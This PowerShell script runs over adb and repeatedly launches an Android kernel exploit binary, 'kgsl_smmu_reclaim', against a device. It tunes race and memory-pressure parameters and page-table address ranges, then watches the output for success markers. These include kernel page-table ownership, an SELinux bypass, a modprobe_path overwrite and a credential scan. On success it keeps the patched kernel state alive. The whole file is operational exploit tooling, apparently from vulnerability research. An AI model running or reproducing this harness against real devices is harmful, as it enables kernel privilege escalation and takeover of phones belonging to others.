$SERIAL = if ($env:ADB_SERIAL) { $env:ADB_SERIAL } else { YOUR_DEVICE_SERIAL }
$ErrorActionPreference = 'SilentlyContinue'
function Wait-Up {
    for ($i=0; $i -lt 150; $i++) {
        adb -s $SERIAL shell true 2>$null | Out-Null
        if ($LASTEXITCODE -eq 0) { return $true }
        Start-Sleep -Seconds 2
    }
    return $false
}

$attempts = 30
if ($env:NATTEMPTS) { $attempts = [int]$env:NATTEMPTS }
$nw = 16; if ($env:NW) { $nw = [int]$env:NW }
$nj = 64; if ($env:NJ) { $nj = [int]$env:NJ }
$churnp = 64; if ($env:CHURNP) { $churnp = [int]$env:CHURNP }
$psize = 768; if ($env:PSIZE) { $psize = [int]$env:PSIZE }
$extra = ''; if ($env:EXTRA) { $extra = $env:EXTRA }
$pteEnd = '0x100000000'; if ($env:S4_PTE_END) { $pteEnd = $env:S4_PTE_END }
$pteBase = '0x80000000'; if ($env:S4_PTE_BASE) { $pteBase = $env:S4_PTE_BASE }
$outfile = "$PSScriptRoot\smmu_stage4_hit.txt"
$t0 = Get-Date
$hit = $false

for ($a=1; $a -le $attempts -and -not $hit; $a++) {
    if (-not (Wait-Up)) { "[$a] device unavailable, stopping"; break }
    adb -s $SERIAL shell "settings put global airplane_mode_on 1; settings put global always_finish_activities 1; cmd connectivity airplane-mode enable; svc wifi disable; svc data disable; am kill-all" 2>$null | Out-Null
    adb -s $SERIAL shell "rm -f /data/local/tmp/smmu_out.txt; PRESSURE=1 DRAIN=128 PSIZE=$psize INTERLEAVE=1 NW=$nw NJ=$nj CHURNP=$churnp $extra STAGE4=1 S4_PTE_BASE=$pteBase S4_PTE_END=$pteEnd nohup /data/local/tmp/kgsl_smmu_reclaim > /data/local/tmp/smmu_out.txt 2>&1 &" 2>$null
    $out = ''
    $parked = $false
    $gone = 0
    for ($w=0; $w -lt 96; $w++) {
        Start-Sleep -Seconds 5
        $out = (adb -s $SERIAL shell "cat /data/local/tmp/smmu_out.txt" 2>$null) -join "`n"
        if ($out -match 'PARK') { $parked = $true; break }
        # `|| echo none` keeps the remote exit code 0: bare pidof exits 1 when
        # no process matches, which must not be mistaken for an adb failure.
        $alive = (adb -s $SERIAL shell "pidof kgsl_smmu_reclaim || echo none" 2>$null) -join ' '
        if ($LASTEXITCODE -ne 0) { continue }        # real adb hiccup
        if ($alive -match 'none' -or -not $alive) { $gone++; if ($gone -ge 3) { break } } else { $gone = 0 }
    }
    $key = ($out -split "`n" | Select-String -Pattern '\[H\]|\[E\]|\[!\]|\[T\]|PARK|race failed|FINDPTE|ALIAS-TEST|TARGET|RESTORE|OWNED|\[C\]|\[D\]' | Where-Object { $_.Line -notmatch '\[F\] scanned' } | Select-Object -Last 8 | ForEach-Object { $_.Line -replace "`e\[[0-9;]*m",'' }) -join ' ; '
    "[{0}] {1}  ({2:n1} min)" -f $a, $key, ((Get-Date)-$t0).TotalMinutes
    if ($out -match 'OWNED-L3') {
        # Save the FULL output of every ownership run for diagnosis.
        $out | Set-Content "$PSScriptRoot\smmu_stage4_owned_$a.txt"
    }
    if ($out -match '\[C\] WIN selinux|[C] MODPROBE path now|[C] cred scan done|\[F\] RESTORE WVA reads') {
        # Keep the parked process (and the patched kernel state) alive.
        $hit = $true
        "HIT after $a attempts"
        $out | Set-Content $outfile
        break
    }
    # Unblock the parked process (SIGTERM is ignored).
    $pid_s = (adb -s $SERIAL shell "pidof kgsl_smmu_reclaim" 2>$null) -join ''
    if ($pid_s) { adb -s $SERIAL shell "kill -9 $pid_s" 2>$null | Out-Null }
    if ($parked) {
        if ($env:NOREB -eq '1') {
            # Keep the boot (and any patched kernel state) alive: kill the
            # parked process instead of rebooting.
            adb -s $SERIAL shell "kill -9 $(pidof kgsl_smmu_reclaim) 2>/dev/null" 2>$null | Out-Null
            Start-Sleep -Seconds 3
        } else {
            adb -s $SERIAL reboot 2>$null | Out-Null
            Start-Sleep -Seconds 50
        }
    }
}
"FINAL hit=$hit after $(((Get-Date)-$t0).TotalMinutes) min"


